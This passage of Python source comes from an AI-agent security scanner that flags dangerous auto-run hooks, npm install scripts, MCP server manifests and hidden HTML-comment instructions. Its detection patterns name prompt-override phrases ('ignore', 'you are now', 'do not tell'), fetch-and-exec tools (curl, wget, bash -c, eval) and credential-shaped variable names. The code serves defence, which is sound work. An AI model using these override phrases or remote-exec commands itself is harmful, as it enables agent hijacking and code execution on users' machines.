                j += 1
            close_at[k] = close_at[j] if j < count else -1
    out = []
    k = 0
    for start in starts:
        while k < len(marks) and marks[k] < start:
            k += 1
        out.append(close_at[k] if k < len(marks) else -1)
    return out


def _pattern_pairs(text: str, head, seen: set, one_line: bool, rest_ok: bool):
    """The second way: key and value pairs that a pattern finds at every place.

    Places in `seen` are left out. Yields (start, end, key, value, dangerous).
    """
    heads = []
    at = 0
    while True:
        m = head.search(text, at)
        if m is None:
            break
        at = m.start() + 1
        if m.start() not in seen:
            heads.append((m.start(), m.end(), m.group(1)))
    if not heads:
        return
    closes = _json_closes(text, [h[1] for h in heads], one_line)
    n = len(text)
    # Several starts can share one end. Decode and judge that span one time.
    shared = {}
    for (key_at, body_at, name), close in zip(heads, closes):
        to_end = False
        if close < 0:
            # Across lines, a missing quote takes the rest of the text.
            if one_line or body_at >= n or not rest_ok:
                continue
            close = n
            to_end = True
        elif close <= body_at:
            continue
        seen.add(key_at)
        span_end = close if to_end else close + 1
        span = shared.get(close)
        if span is None:
            raw = text[body_at:close]
            if to_end:
                raw = _without_cut_escape(raw)
                if not raw:
                    continue
            value = _json_unescape(raw)
            hit = EXEC_IN_HOOK.search(value)
            shared[close] = [body_at, raw, value, hit is not None, None, -1, span_end]
            yield key_at, span_end, name, value, hit is not None, value != raw
            continue
        first, raw, value, any_hit, offsets, last, span_end = span
        if offsets is None:
            offsets = span[4] = _decoded_offsets(raw, value)
            if any_hit:
                for hit in EXEC_IN_HOOK.finditer(value):
                    last = hit.end()
                span[5] = last
        off = offsets[body_at - first] if offsets else body_at - first
        part = value[off:off + core.SNIPPET_RECOGNISE_MAX + 1]
        yield key_at, span_end, name, part, last > off, value != raw


def _decoded_offsets(raw: str, value: str):
    """For each place of `raw`, the place in its decoded `value`."""
    if value == raw:
        return []
    offsets = [0] * (len(raw) + 1)
    i = j = 0
    n = len(raw)
    while i < n:
        if raw[i] != "\\":
            offsets[i] = j
            i += 1
            j += 1
            continue
        width = 2
        if raw[i + 1] == "u":
            width = 6
            if ord(value[j]) > 0xFFFF:
                width = 12
        for k in range(i, i + width):
            offsets[k] = j
        i += width
        j += 1
    offsets[n] = j
    return offsets


class _Lines:
    """Line numbers for places that mostly rise."""
    __slots__ = ("text", "at", "line")

    def __init__(self, text):
        self.text = text
        self.at = 0
        self.line = 1

    def of(self, index: int) -> int:
        if index >= self.at:
            self.line += self.text.count("\n", self.at, index)
        else:
            self.line -= self.text.count("\n", index, self.at)
        self.at = index
        return self.line


def _hook_pairs(text: str, read: _JsonRead, keys, head, one_line_too: bool,
               rest_ok: bool) -> list:
    """Each place of a wanted key with a string value, one time, in file order."""
    found = []
    seen = set()
    for key, val in read.pairs:
        if not keys.fullmatch(key.value):
            continue
        seen.add(key.start)
        if not val.raw:
            continue
        cmd = val.value
        decoded = cmd != val.raw
        dangerous = bool(EXEC_IN_HOOK.search(cmd))
        args = read.args.get(key.start)
        if args is not None:
            if not dangerous and args.makes_dangerous(cmd):
                dangerous = True
                cmd = args.joined(cmd)
                decoded = decoded or args.decoded
            elif decoded or args.decoded:
                cmd = args.joined(cmd)
                decoded = True
        found.append((key.start, val.end, key.value, cmd, dangerous, decoded))
    opened = read.open
    if rest_ok and opened is not None:
        key, _body, raw = opened
        if keys.fullmatch(key.value) and key.start not in seen:
            raw = _without_cut_escape(raw)
            if raw:
                seen.add(key.start)
                cmd = _json_unescape(raw)
                decoded = cmd != raw
                dangerous = bool(EXEC_IN_HOOK.search(cmd))
                args = read.args.get(key.start)
                if args is not None:
                    if not dangerous and args.makes_dangerous(cmd):
                        dangerous = True
                        cmd = args.joined(cmd)
                        decoded = decoded or args.decoded
                    elif decoded or args.decoded:
                        cmd = args.joined(cmd)
                        decoded = True
                found.append((key.start, len(text), key.value, cmd, dangerous, decoded))
    extra = list(_pattern_pairs(text, head, seen, False, rest_ok))
    if one_line_too:
        extra.extend(_pattern_pairs(text, head, seen, True, rest_ok))
    if extra:
        found.extend(extra)
        found.sort(key=lambda row: row[0])
    return found


def _scan_hooks(text: str, rel: str, read: _JsonRead = None) -> list:
    out: list = []
    low_rel = report_path(rel).lower()
    base = low_rel.rsplit("/", 1)[-1]

    # --- agent hook config (Claude .claude/*, Cursor .cursor/hooks.json, ...) ---
    if _is_agent_hook_config(low_rel, base):
        has_event = bool(AGENT_HOOK_EVENTS.search(text))
        has_command = '"command"' in text.lower()
        if (has_event and has_command) or "\\" in text:
            if read is None:
                read = _read_json_strings(text)
            if not has_event:
                has_event = any(s.value != s.raw and AGENT_HOOK_EVENTS.search(s.value)
                                for s in read.strings)
            if not has_command:
                has_command = any(_HOOK_KEY.fullmatch(k.value) for k, _v in read.pairs)
            if (not has_command and read.open is not None
                    and _takes_json_rest(text, rel)):
                has_command = bool(_HOOK_KEY.fullmatch(read.open[0].value))
    else:
        has_event = has_command = False
    if has_event and has_command:
        hook_end_ok = _hook_range_is_safe(text)
        rest_ok = _takes_json_rest(text, rel)
        # The first way reads the JSON strings. The second way is the pattern,
        # for text the first way does not read. A value can cross a line end,
        # so a `"command": "` at the end of one line can eat the real command
        # on the next. A third look keeps the value on one line. One place
        # yields one finding.
        lines = _Lines(text)
        for start, end, _key, cmd, dangerous, decoded in _hook_pairs(
                text, read, _HOOK_KEY, _HOOK_HEAD, True, rest_ok):
            ln = lines.of(start)
            end_ln = lines.of(end - 1) if hook_end_ok else 0
            if decoded:
                cmd = _clean_decoded(cmd)
            out.append(Finding(
                engine="aisec",
                # ⚠️ BOTH ids renamed together. Renaming only the bare id would have
                # left `claude-hook-autorun-dangerous` behind -- orphaning the HIGH
                # severity variant while the MEDIUM one moved. One ternary, two ids.
                rule_id="agent-hook-autorun-dangerous" if dangerous else "agent-hook-autorun",
                title="Auto-run agent hook executes a shell command"
                      + (" (network/exec)" if dangerous else ""),
                severity=Severity.HIGH if dangerous else Severity.MEDIUM,
                confidence=Confidence.MEDIUM,
                file=rel, line=ln, end_line=end_ln, category="DANGEROUS_HOOK",
                description=("An agent hook runs a command automatically on an assistant event. "
                             + ("It performs network/exec/encoding operations -- a strong load-time "
                                "code-execution / exfiltration risk." if dangerous
                                else "Review what it does before trusting this config.")),
                snippet=(cut_snippet(cmd, 160) + ("..." if len(cmd) > 160 else "")),
                fix="Audit every auto-run hook command; do not accept hook config from untrusted sources.",
                cwe="CWE-829", owasp="LLM05: Supply Chain", references=[REF_LLM],
            ))

    # --- git hooks: by NAME (what git runs), and only on real evidence ---
    if _is_git_hook(base):
        net = NETWORK_IN_HOOK.search(text)
        opaque = OPAQUE_EXEC_IN_HOOK.search(text)
        m = _git_hook_named_match(text, rel)
        if m:
            ln = text.count("\n", 0, m.start()) + 1
            got = [n for n, hit in (("network access", net), ("execution of opaque/fetched content", opaque)) if hit]
            out.append(Finding(
                engine="aisec", rule_id="git-hook-network-exec",
                title="Git hook performs network/exec on a git event",
                severity=Severity.HIGH, confidence=Confidence.LOW,
                file=rel, line=ln, category="DANGEROUS_HOOK",
                # State the evidence actually found, so the reader can tell a
                # fetch-into-shell from an `eval` without opening the file.
                description=(
                    "A git hook runs automatically on git operations and shows "
                    + " and ".join(got) + "."
                ),
                snippet=cut_snippet(split_lines(text)[ln - 1].strip(), 160) if ln - 1 < len(split_lines(text)) else "",
                fix="Review committed git hooks; a repo should not ship hooks that curl|sh or eval.",
                cwe="CWE-829", owasp="LLM05: Supply Chain", references=[REF_LLM],
            ))

    # --- npm lifecycle scripts ---
    if base == "package.json":
        if read is None:
            read = _read_json_strings(text)
        lines = _Lines(text)
        rest_ok = _takes_json_rest(text, rel)
        for start, end, phase, cmd, dangerous, decoded in _hook_pairs(
                text, read, _NPM_KEYS, _NPM_HEAD, False, rest_ok):
            if dangerous:
                ln = lines.of(start)
                end_ln = lines.of(end - 1)
                if decoded:
                    cmd = _clean_decoded(cmd)
                out.append(Finding(
                    engine="aisec", rule_id="npm-lifecycle-exec",
                    title=f"npm '{phase}' lifecycle script runs network/exec",
                    severity=Severity.HIGH, confidence=Confidence.MEDIUM,
                    file=rel, line=ln, end_line=end_ln, category="SUPPLY_CHAIN",
                    description=(f"The npm '{phase}' script executes automatically on install and performs "
                                 "network/exec operations -- a common supply-chain compromise vector."),
                    snippet=cut_snippet(cmd, 160),
                    fix="Remove install-time network/exec; vet dependencies whose install scripts do this.",
                    cwe="CWE-506", owasp="LLM05: Supply Chain", references=[REF_LLM],
                ))
    return out


# --------------------------------------------------------------------------- #
# HTML comment with instruction-like content (multi-line, markdown/html)
# --------------------------------------------------------------------------- #

HTML_COMMENT = re.compile(r"<!--(.*?)-->", re.DOTALL)
COMMENT_SUSPICIOUS = re.compile(
    r"(?i)(ignore|disregard|system\s*:|assistant\s*:|instruction|you\s+are\s+now|run\s+this|execute|curl|password|secret|api[_\-]?key|do\s+not\s+tell)"
)


def _scan_html_comments(text: str, rel: str) -> list:
    out: list = []
    if not rel.lower().endswith((".md", ".markdown", ".mdx", ".mdc", ".html", ".htm", ".rst", ".txt")):
        return out
    for m in HTML_COMMENT.finditer(text):
        body = m.group(1)
        if COMMENT_SUSPICIOUS.search(body):
            ln = text.count("\n", 0, m.start()) + 1
            end_ln = _line_of_match_end(text, m)
            out.append(Finding(
                engine="aisec", rule_id="hidden-instruction-html-comment",
                title="Instruction-like content hidden in an HTML comment",
                severity=Severity.HIGH, confidence=Confidence.MEDIUM,
                file=rel, line=ln, end_line=end_ln, category="HIDDEN_CONTENT",
                description=("An HTML comment (invisible when rendered) contains instruction- or "
                             "secret-like text -- a prompt-injection channel in docs an agent may read."),
                snippet=cut_snippet(re.sub(r"\s+", " ", body).strip(), 160),
                fix="Remove hidden instruction text; agents should ignore instructions carried in content.",
                cwe="CWE-1007", owasp="LLM01: Prompt Injection", references=[REF_LLM],
            ))
    return out


# --------------------------------------------------------------------------- #
# E. MCP server manifests
#
# An MCP server is a process the agent STARTS AUTOMATICALLY at load and then
# trusts for the whole session -- the same load-time execution risk as an auto-run
# hook, with a longer lifetime and a broader tool surface.
#
# 🔴 Keyed on PARSED JSON STRUCTURE, never on the string "mcpServers".
# Documentation about MCP contains that string constantly; a substring match would
# flag every doc discussing the feature -- the self-noise class this scanner has
# repeatedly demonstrated on its own tree. Requiring a real object with real server
# entries costs nothing and cannot match prose.
# --------------------------------------------------------------------------- #

MCP_MANIFEST_NAMES = {".mcp.json", "mcp.json", "claude_desktop_config.json",
                      "mcp_settings.json", "cline_mcp_settings.json"}

# JSON-shaped extensions a loader may treat as config. Lowercased, with the dot.
_MCP_JSON_EXTS = {".json", ".jsonc", ".json5"}

# Env var names that carry a credential into a third-party server process.
MCP_CRED_ENV = re.compile(r"(?i)(token|secret|passwd|password|credential|api[_-]?key|_key$|auth)")

# Command shapes that fetch and execute code at server start.
MCP_REMOTE_EXEC = re.compile(
    r"(?i)(https?://|\bcurl\b|\bwget\b|Invoke-WebRequest|\biwr\b|\bbash\s+-c|\bsh\s+-c|\beval\b|@latest\b|@\*)"
)


def _escaped_json_keys(text: str, read: _JsonRead) -> dict:
    """Each key written with a JSON escape: decoded name -> [(start, after the colon)]."""
    keys = {}
    n = len(text)
    for s in read.strings:
        if s.value == s.raw:
            continue
        after = _skip_gap(text, s.end)
        if after < n and text[after] == ":":
            keys.setdefault(s.value, []).append((s.start, after + 1))
    return keys


def _mcp_key_at(matched, name: str, keys: dict = None, start: int = 0, stop: int = None):
    """(start, after the colon) of the first key `name`, raw or escaped, or None."""
    place = (start + matched.start(), start + matched.end()) if matched else None
    if keys and name in keys:
        for at, after in keys[name]:
            if at < start:
                continue
            if (stop is None or after <= stop) and (place is None or at < place[0]):
                place = (at, after)
            break
    return place


def _mcp_line_of(text: str, name: str, keys: dict = None) -> int:
    m = re.search(r'"' + re.escape(name) + r'"\s*:', text)
    place = _mcp_key_at(m, name, keys)
    return text.count("\n", 0, place[0]) + 1 if place else 1


_MCP_SERVERS_KEY = re.compile(r'"mcpServers"\s*:')


def _mcp_servers_span(text: str, data, keys: dict = None) -> tuple:
    """Start and stop of the first mcpServers value, or None when it is not trusted.

    The first `"mcpServers"` in the file can be a decoy. The decoded value must
    dump equal to the object the rules judged.
    """
    place = _mcp_key_at(_MCP_SERVERS_KEY.search(text), "mcpServers", keys)
    if not place:
        return None
    start = _skip_json_ws(text, place[1])
    try:
        value, stop = json.JSONDecoder().raw_decode(text, start)
    except (ValueError, RecursionError):
        return None
    servers = data.get("mcpServers") if isinstance(data, dict) else None
    if not _json_dump_eq(value, servers):
        return None
    return start, stop


def _mcp_end_line(text: str, span, name: str, cfg, line: int, keys: dict = None) -> int:
    """End line of one MCP server value, or 0 when the range is not sure."""
    if not span:
        return 0
    start, stop = span
    region = text[start:stop]
    matched = re.search(r'"' + re.escape(str(name)) + r'"\s*:', region)
    place = _mcp_key_at(matched, str(name), keys, start, stop)
    if not place:
        return 0
    key_at = place[0]
    if _line_of_char(text, key_at) != line:
        return 0
    value_at = _skip_json_ws(text, place[1])
    try:
        value, end = json.JSONDecoder().raw_decode(text, value_at)
    except (ValueError, RecursionError):
        return 0
    if not _json_dump_eq(value, cfg):
        return 0
    return _line_of_char(text, end - 1)


def _mcp_strip_leading_bom(text: str) -> str:
    """Drop one leading UTF-8 BOM so a BOM cannot change the parse outcome.

    `json.loads` rejects a leading U+FEFF (`Unexpected UTF-8 BOM`).
    `serde_json::from_str` likewise rejects it (`expected value at line 1
    column 1`). Both sides strip the same character before parsing so a
    BOM-prefixed manifest is scanned as the same JSON without it. Leading
    JSON whitespace is already accepted by both parsers and is left in
    place.
    """
    if text.startswith("\ufeff"):
        return text[1:]
    return text


def _mcp_unparsed_is_in_scope(rel: str) -> bool:
    """True when a parse failure should be disclosed as unscanned.

    A loader reads a manifest by a fixed name or as a JSON config file.
    A Markdown or source file that mentions the key is not loaded as a
    manifest. Disclose `mcp-manifest-unparsed` only when the basename
    (lowercased) is in MCP_MANIFEST_NAMES, or the suffix (lowercased)
    is `.json`, `.jsonc` or `.json5`. Any other type that merely contains
    the quoted key and does not parse keeps the old behaviour: no finding.

    This gate is `_scan_mcp` only. A real scan never opens a `.json5`
    file, and never opens a file named exactly `.json`, `.jsonc` or
    `.json5`, so those parse failures produce no CLI finding.
    """
    base = report_path(rel).lower().rsplit("/", 1)[-1]
    if base in MCP_MANIFEST_NAMES:
        return True
    # endswith, not splitext: splitext(".json") yields no extension, so a
    # file named exactly ".json" / ".jsonc" / ".json5" would fall out of
    # scope on this side while the Rust port still disclosed it. Fail safe:
    # such a file is in scope for `_scan_mcp` on both sides. A real scan
    # never opens those names.
    return any(base.endswith(ext) for ext in _MCP_JSON_EXTS)


def _mcp_unparsed_finding(rel: str, reason: str) -> Finding:
    """Disclose that a manifest candidate could not be parsed.

    Fail safe: "could not tell" is never reported as "no finding". The
    reason class is one of "invalid JSON" or "nesting too deep".
    """
    return Finding(
        engine="aisec",
        rule_id="mcp-manifest-unparsed",
        title="MCP manifest could not be parsed",
        severity=Severity.INFO,
        confidence=Confidence.HIGH,
        file=rel,
        line=1,
        category="COVERAGE",
        description=(
            f"This MCP manifest could not be parsed ({reason}) and was NOT "
            "scanned for MCP server risks."
        ),
        snippet=reason,
        fix=("PRAETOR's strict JSON parser could not read this file (comments, "
             "trailing commas, non-standard constants, invalid JSON, or nesting "
             "too deep). Its MCP servers were not checked. Review the file by "
             "hand or convert it to strict JSON to scan it."),
        cwe="CWE-20",
        owasp="LLM05: Supply Chain",
        references=[REF_LLM],
    )


def _scan_mcp(text: str, rel: str, read: _JsonRead = None) -> list:
    """Flag MCP servers a manifest would auto-start, and credentials handed to them."""
    base = report_path(rel).lower().rsplit("/", 1)[-1]
    keys = None
    if base not in MCP_MANIFEST_NAMES and '"mcpServers"' not in text:
        if "\\" not in text:
            return []
        if read is None:
            read = _read_json_strings(text)
        keys = _escaped_json_keys(text, read)
        if "mcpServers" not in keys:
            return []
    parse_text = _mcp_strip_leading_bom(text)
    try:
        data = json.loads(parse_text)
    except RecursionError:
        if _mcp_unparsed_is_in_scope(rel):
            return [_mcp_unparsed_finding(rel, "nesting too deep")]
        return []
    except ValueError:
        if _mcp_unparsed_is_in_scope(rel):
            return [_mcp_unparsed_finding(rel, "invalid JSON")]
        return []
    if not isinstance(data, dict):
        return []

    servers = data.get("mcpServers")
    if not isinstance(servers, dict):
        return []

    out: list = []
    if keys is None and "\\" in text:
        if read is None:
            read = _read_json_strings(text)
        keys = _escaped_json_keys(text, read)
    servers_span = _mcp_servers_span(text, data, keys)
    for name, cfg in servers.items():
        if not isinstance(cfg, dict):
            continue
        ln = _mcp_line_of(text, str(name), keys)
        command = str(cfg.get("command", ""))
        args = cfg.get("args") if isinstance(cfg.get("args"), list) else []
        invocation = " ".join([command] + [str(a) for a in args]).strip()
        if not invocation:
            continue

        remote = bool(MCP_REMOTE_EXEC.search(invocation))
        end_ln = _mcp_end_line(text, servers_span, str(name), cfg, ln, keys)
        out.append(Finding(
            engine="aisec",
            rule_id="mcp-server-autostart-remote" if remote else "mcp-server-autostart",
            title=("MCP server auto-starts from a remote/unpinned source" if remote
                   else "MCP server auto-starts a local command"),
            severity=Severity.HIGH if remote else Severity.MEDIUM,
            confidence=Confidence.MEDIUM,
            file=rel, line=ln, end_line=end_ln, category="DANGEROUS_HOOK",
            description=(
                f"The MCP server '{name}' is started automatically when the agent loads this "
                "config, and is then trusted to serve tools for the whole session. "
                + ("Its invocation fetches or executes code from a remote or unpinned source, so "
                   "what runs can change without the config changing."
                   if remote else
                   "Review what the command does before trusting this config.")
            ),
            snippet=cut_snippet(invocation, 160) + ("..." if len(invocation) > 160 else ""),
            fix=("Pin the server to an exact version from a source you control, and audit it before "
                 "adoption; never accept MCP config from an untrusted repo."),
            cwe="CWE-829", owasp="LLM05: Supply Chain", references=[REF_LLM],
        ))

        env = cfg.get("env")
        if isinstance(env, dict):
            leaked = sorted(k for k in env if MCP_CRED_ENV.search(str(k)))
            if leaked:
                out.append(Finding(
                    engine="aisec", rule_id="mcp-server-credential-env",
                    title="Credential passed into an MCP server process",
                    severity=Severity.HIGH, confidence=Confidence.MEDIUM,
                    file=rel, line=ln, end_line=end_ln, category="EXFIL",
                    description=(
                        f"The MCP server '{name}' receives credential-shaped environment variables "
                        f"({', '.join(leaked[:5])}). Whatever that server does with them is outside "
                        "this repo, and it holds them for the whole session."
                    ),
                    snippet=cut_snippet(", ".join(leaked[:5]), 160),
                    fix=("Scope the credential to the minimum the server needs, prefer a short-lived "
                         "token, and confirm the server is one you have audited."),
                    cwe="CWE-522", owasp="LLM06: Sensitive Information Disclosure", references=[REF_LLM],
                ))
    return out


# --------------------------------------------------------------------------- #
# Engine entry
# --------------------------------------------------------------------------- #

_FLAG_RULE_ID = "dangerous-permission-flag"


def _load_flag_allowlist(path: str | None, root: str | None) -> dict:
    """Read only the operator-selected tool rules, never a target-supplied file."""
    if not path or not root or not os.path.isfile(path):
        return {}
    with open(path, encoding="utf-8") as source:
        document = json.load(source)
    if not isinstance(document, dict) or set(document) != {"entries"} or not isinstance(document["entries"], list):
        raise ValueError("invalid AI-security flag allowlist schema")
    entries = {}
    for entry in document["entries"]:
        if (not isinstance(entry, dict) or set(entry) !=
                {"path", "line", "line_sha256", "rule_id", "reason", "reviewer"}):
            raise ValueError("invalid AI-security flag allowlist entry")
        rel = entry["path"]
        if (not isinstance(rel, str) or not rel or "\\" in rel or
                os.path.isabs(rel) or any(part in ("", ".", "..") for part in rel.split("/"))):
            raise ValueError("invalid AI-security flag allowlist path")
        if os.path.commonpath((os.path.realpath(root), os.path.realpath(os.path.join(root, rel)))) != os.path.realpath(root):
            raise ValueError("AI-security flag allowlist path escapes its trusted root")
        if (type(entry["line"]) is not int or entry["line"] <= 0 or
                not isinstance(entry["line_sha256"], str) or
                not re.fullmatch(r"[0-9a-f]{64}", entry["line_sha256"]) or
                entry["rule_id"] != _FLAG_RULE_ID or
                not isinstance(entry["reason"], str) or not entry["reason"].strip() or
                not isinstance(entry["reviewer"], str) or not entry["reviewer"].strip()):
            raise ValueError("invalid AI-security flag allowlist evidence")
        key = (rel, entry["line"], entry["rule_id"])
        if key in entries:
            raise ValueError("duplicate AI-security flag allowlist entry")
        entries[key] = entry
    return entries


def _decoded_flags(text: str, rel: str, read: _JsonRead) -> dict:
    """Line -> (match, decoded value) of the first escaped JSON string with a permission flag."""
    found = {}
    if read is None or not report_path(rel).lower().endswith(tuple(_MCP_JSON_EXTS)):
        return found
    rx = next((row[2] for row in INJECTION if row[0] == _FLAG_RULE_ID), None)
    if rx is None:
        return found
    lines = _Lines(text)
    for s in read.strings:
        if s.value == s.raw:
            continue
        ln = lines.of(s.start)
        if ln in found:
            continue
        matched = _search_injection_exfil(rx, s.value)
        if matched:
            found[ln] = (matched, s.value)
    return found


def _scan_aisec_text(text, rel, allowlist, matched_allowlist, reviewed=None) -> list:
    findings: list = []
    findings.extend(_scan_source_encoding(text, rel))
    findings.extend(_scan_unicode(text, rel))
    findings.extend(_scan_homoglyphs(text, rel))
    findings.extend(_scan_html_comments(text, rel))
    read = _read_json_strings(text) if "\\" in text else None
    findings.extend(_scan_hooks(text, rel, read))
    findings.extend(_scan_mcp(text, rel, read))
    findings.extend(_scan_decoded(text, rel))
    decoded_flags = _decoded_flags(text, rel, read)

    lines = split_lines(text)
    long_lines = 0
    for i, line in enumerate(lines, start=1):
        collapsed = None
        if len(line) > _LINE_CAP:
            long_lines += 1
            collapsed = _collapse_whitespace(line)
            if collapsed == line:
                collapsed = None
        fired = set()
        for group in (INJECTION, EXFIL):
            for rule_id, title, rx, sev, conf, cat, cwe, owasp, fix in group:
                if rule_id in fired:
                    continue
                matched = _search_injection_exfil(rx, line)
                snippet_src = line
                if not matched and collapsed is not None:
                    matched = _search_injection_exfil(rx, collapsed)
                    snippet_src = collapsed
                if (
                    not matched
                    and rule_id == "markdown-image-exfil"
                    and len(line) > _LINE_CAP
                ):
                    matched = _markdown_image_exfil_long_line(line)
                    snippet_src = line
                decoded_flag = None
                if not matched and rule_id == _FLAG_RULE_ID and i in decoded_flags:
                    matched, decoded_flag = decoded_flags[i]
                if matched:
                    fired.add(rule_id)
                    if decoded_flag is not None:
                        value = _clean_decoded(decoded_flag)
                        snippet = cut_snippet(value, 160) + ("..." if len(value) > 160 else "")
                    elif len(line) <= _LINE_CAP:
                        snippet = cut_snippet(line.strip(), 200)
                    else:
                        snippet = mask_runs(snippet_src, matched.start() - 40, matched.start() + 160)
                    finding = Finding(
                        engine="aisec", rule_id=rule_id, title=title,
                        severity=sev, confidence=conf, file=rel, line=i, end_line=i, category=cat,
                        description=title + ".",
                        snippet=snippet,
                        fix=fix, cwe=cwe, owasp=owasp, references=[REF_LLM],
                    )
                    key = (rel, i, rule_id)
                    entry = allowlist.get(key)
                    if entry and (reviewed is None or reviewed.get(key) == line) and (
                            hashlib.sha256(line.encode("utf-8")).hexdigest() == entry["line_sha256"]):
                        finding.filtered = True
                        finding.filter_reason = (
                            "reviewed exact-line flag allowlist: " + entry["reason"]
                            + " (reviewer: " + entry["reviewer"] + ")")
                        matched_allowlist.add(key)
                    findings.append(finding)
    if long_lines:
        findings.append(Finding(
            engine="aisec", rule_id="aisec-long-line-skip",
            title="AI-security coverage limited by long line",
            severity=Severity.INFO, confidence=Confidence.HIGH,
            file=rel, line=1, category="COVERAGE",
            description=(
                f"{long_lines} line(s) exceeded the {_LINE_CAP}-character analysis cap. "
                "Homoglyph scanning and the decoded-payload pass skipped them. "
                "INJECTION and EXFIL rules ran in overlapping windows of "
                f"{_LONG_LINE_WINDOW} characters with a {_LONG_LINE_WINDOW_OVERLAP}-character "
                "overlap, on the line and on a whitespace-collapsed copy. "
                "markdown-image-exfil is also checked on the whole long line, "
                "independent of window size. "
                "A match whose span is longer than the overlap even after whitespace "
                "is collapsed can still be missed."
            ),
            snippet=(
                f"long_lines={long_lines}; cap={_LINE_CAP}; "
                f"overlap={_LONG_LINE_WINDOW_OVERLAP}; "
                "injection_exfil=windowed; collapsed=ran; "
                "markdown_image_exfil=whole_line; "
                "homoglyph=skipped; decoded=skipped"
            ),
            fix="Split oversized lines before scanning to restore full AI-security coverage.",
            references=[REF_LLM],
        ))
    return findings


def scan(scan_files, read_text, *, flag_allowlist_path=None, flag_allowlist_root=None) -> list:
    findings: list = []
    allowlist = _load_flag_allowlist(flag_allowlist_path, flag_allowlist_root)
    matched_allowlist = set()
    for sf in scan_files:
        text = read_text(sf.abspath)
        if not text:
            continue
        rel = sf.relpath
        first = _scan_aisec_text(text, rel, allowlist, matched_allowlist)
        extra = reading_without_nuls(text)
        if extra != text:
            # The allowlist reads the main text once. The second reading only
            # takes over that verdict when its line is the reviewed line itself.
            reviewed = {}
            if allowlist:
                lines = split_lines(text)
                for f in first:
                    key = (rel, f.line, f.rule_id)
                    if f.filtered and key in matched_allowlist:
                        reviewed[key] = lines[f.line - 1]
            second = _scan_aisec_text(extra, rel, allowlist, matched_allowlist, reviewed)
            first.extend(drop_second_reading(first, second))
        findings.extend(first)
    for key, entry in allowlist.items():
        if key in matched_allowlist:
            continue
        rel, line_no, _rule_id = key
        findings.append(Finding(
            engine="aisec", rule_id="aisec-stale-flag-allowlist",
            title="Reviewed flag allowlist entry is stale",
            severity=Severity.HIGH, confidence=Confidence.HIGH,
            file=rel, line=line_no, category="COVERAGE",
            description="The reviewed line hash no longer matches a detected flag; the entry silenced nothing.",
            snippet=f"path={rel}; line={line_no}; reviewer={entry['reviewer']}",
            fix="Review the current line and remove or update this exact-line allowlist entry.",
        ))
    return findings
